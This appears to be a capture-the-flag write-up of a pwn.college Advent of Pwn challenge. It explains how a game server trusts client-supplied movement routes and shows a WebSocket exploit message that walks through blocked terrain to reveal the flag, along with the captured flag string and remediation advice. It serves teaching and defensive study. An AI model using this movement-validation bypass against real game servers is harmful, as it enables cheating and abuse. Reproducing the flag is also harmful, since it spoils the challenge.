---
title: "Advent of Pwn — Day 01: Northlight"
description: "Northlight is a browser-based, peer-to-peer MMORPG set at the North Pole. Players can train skills, fight monsters, complete quests, and interact with other elves. Santa and the North Pole are located beyond…"
published: "2026-12-02"
updated: "2026-12-02"
event: "advent-of-pwn"
category: "Binary Exploitation"
kind: "writeup"
status: "solved"
tags: ["Binary Exploitation", "advent-of-pwn", "Writeup"]
readingTime: 4
wordCount: 733
featured: true
sourcePath: "~/ctf/advent-of-pwn/day-01-northlight/WRITEUP.md"
---

# Advent of Pwn — Day 01: Northlight

## Challenge overview

Northlight is a browser-based, peer-to-peer MMORPG set at the North Pole. Players can train skills, fight monsters, complete quests, and interact with other elves. Santa and the North Pole are located beyond the Northlight Veil, a ring of blocked tiles that prevents ordinary movement into the central area.

The objective is to reach the North Pole and recover the flag stitched into its banner.

## Flag

```text
pwn.college{8NCzYxP-6v0bf40ElFfh8zknQBn.0FOzgzNywyNyQzM3EzW}
```

## Environment and architecture

Connecting with:

```bash
ssh hacker@dojo.pwn.college
```

places the player in the `day-01-northlight` environment. The application source is under `/challenge`, and a Node.js server listens on remote TCP port 80. The browser communicates with the game server over the WebSocket endpoint `/ws`.

The relevant components are:

| File | Responsibility |
| --- | --- |
| `server/main.js` | HTTP/WebSocket server, privilege dropping, persistent player state, and initial flag read |
| `server/server.js` | Game commands, movement, object interactions, quests, and combat |
| `server/player.js` | Player creation, save loading, inventory, and equipment |
| `shared/constants.js` | Map dimensions, spawn position, and Pole coordinates |
| `shared/world/gen.js` | Deterministic terrain and object generation |
| `shared/world/pathfind.js` | Client-side pathfinding and collision-aware movement helpers |
| `shared/protocol.js` | Client/server and peer-to-peer message formats |

At startup, `main.js` reads `/flag` before dropping privileges:

```js
const flag = readFlag();
```

It then passes a closure returning that value to each `GameServer` instance:

```js
const game = new GameServer({
  now: () => Date.now(),
  emit: (evt) => (evt.e === 'save' ? keepElf(evt.blob) : send(evt)),
  flag: () => flag,
});
```

Consequently, reading `/flag` directly is unnecessary. The intended disclosure path is an in-game object interaction.

## Locating the objective

`shared/constants.js` defines a fresh player's spawn and the Pole's position:

```js
export const POLE = { x: 96, y: 96 };
export const SPAWN = { x: 96, y: 133 };
```

`shared/world/gen.js` deterministically places the Pole:

```js
placeObj('pole', POLE.x, POLE.y);
```

Because object IDs are assigned sequentially before the world is returned, the generated Pole has object ID `12`. This was confirmed locally by importing the world generator and selecting the object whose type is `pole`.

The Pole's definition in `shared/data/resources.js` maps its interaction to `use: 'flag'`.

## Flag disclosure path

When an object interaction completes, `GameServer.objTick()` in `server/server.js` dispatches on the object's `use` value. The `flag` branch has no quest, item, level, or peer prerequisites:

```js
case 'flag': {
  const santa = this.world.npcs.find((n) => n.type === 'santa');
  this.addFx(['flag', o.x, o.y]);
  if (santa) this.addFx(['emote', 'n:' + santa.id, 'wave']);
  this.sfx('levelup'); this.sfx('santa');
  this.emit({ e: 'flag' });
  this.msg('You haul on the halyard, and the great banner comes down the Pole and into your arms.', 'lore');
  return this.msg(`Stitched along the hem: ${this.io.flag()}`, 'quest');
}
```

To invoke this branch, the player must issue an `obj` command for object `12` and become orthogonally adjacent to its one-tile rectangle. From the spawn at `(96,133)`, the destination `(96,97)` satisfies this requirement.

The obstacle is the Northlight Veil. Its terrain is marked blocked in the generated world, so the normal client-side pathfinder will not produce a direct northbound route through it.

## Vulnerability: server-side routes omit collision validation

The client and server share collision-aware pathfinding code. In particular, `shared/world/pathfind.js` defines `canStep()`, which rejects blocked destination tiles and prevents diagonal corner cutting.

The server, however, does not use this helper when accepting a client-supplied route. `GameServer.plot()` checks only:

1. That `dirs` is a string of at most `MAX_ROUTE` characters.
2. That the route starts at the player's current position or a tile already in the current path.
3. That every direction character is between `0` and `7`.
4. That every resulting coordinate remains within map bounds.

The relevant loop is:

```js
for (const ch of dirs) {
  const d = ch.charCodeAt(0) - 48;
  if (!(d >= 0 && d < 8)) return null;
  x += DIR_DX[d]; y += DIR_DY[d];
  if (x < 0 || y < 0 || x >= MAP_W || y >= MAP_H) return null;
  path.push([x, y]);
}
```

There is no call to `world.blocked()`, `canStep()`, or an equivalent collision check. On each game tick, `tickMove()` trusts the next queued coordinate and assigns it directly to the player:

```js
const [x, y] = p.path.shift();
p.x = x; p.y = y;
```

This creates a server-side movement-validation flaw. A client can bypass the normal pathfinder and submit a route through the Veil or any other blocked terrain.

## Exploitation

Direction `0` means north:

```js
export const DIR_DX = [0, 1, 0, -1, 1, 1, -1, -1];
export const DIR_DY = [-1, 0, 1, 0, -1, 1, 1, -1];
```

The exploit performs the following steps:

1. Connect to `ws://127.0.0.1/ws` from the remote challenge environment.
2. Send a fresh `boot` command, ensuring the player starts at `(96,133)`.
3. Wait for the `init` event and read the authoritative spawn coordinates.
4. Send an `obj` command targeting Pole object `12`.
5. Attach a route containing 36 north steps: `'0'.repeat(36)`.
6. The route ends at `(96,97)`, directly south of the Pole.
7. On the next object-interaction tick, receive the message containing the flag.

The core command is:

```js
socket.send(JSON.stringify({
  c: 'obj',
  id: 12,
  x: 96,
  y: 133,
  dirs: '0'.repeat(36),
}));
```

The complete exploit is saved as `solve.mjs`. Run it from the project root with:

```bash
ssh -T hacker@dojo.pwn.college \
  'cd /challenge && node --input-type=module' \
  < day-01-northlight/solve.mjs
```

Verified output:

```text
Stitched along the hem: pwn.college{8NCzYxP-6v0bf40ElFfh8zknQBn.0FOzgzNywyNyQzM3EzW}
```

## Root cause and remediation

The root cause is trusting the browser to perform collision-aware pathfinding. The server treats a client-provided sequence of coordinates as valid merely because each encoded direction is syntactically valid and remains inside the map.

The fix is to validate every step on the server using the same movement rules as `canStep()`:

- Reject a step whose destination is blocked.
- For diagonal movement, reject the step if either adjacent orthogonal tile is blocked.
- Apply the validation both when replacing a route and when extending an existing route.

Collision validation only in the browser is insufficient because an attacker can send arbitrary WebSocket messages without using the browser's pathfinder.
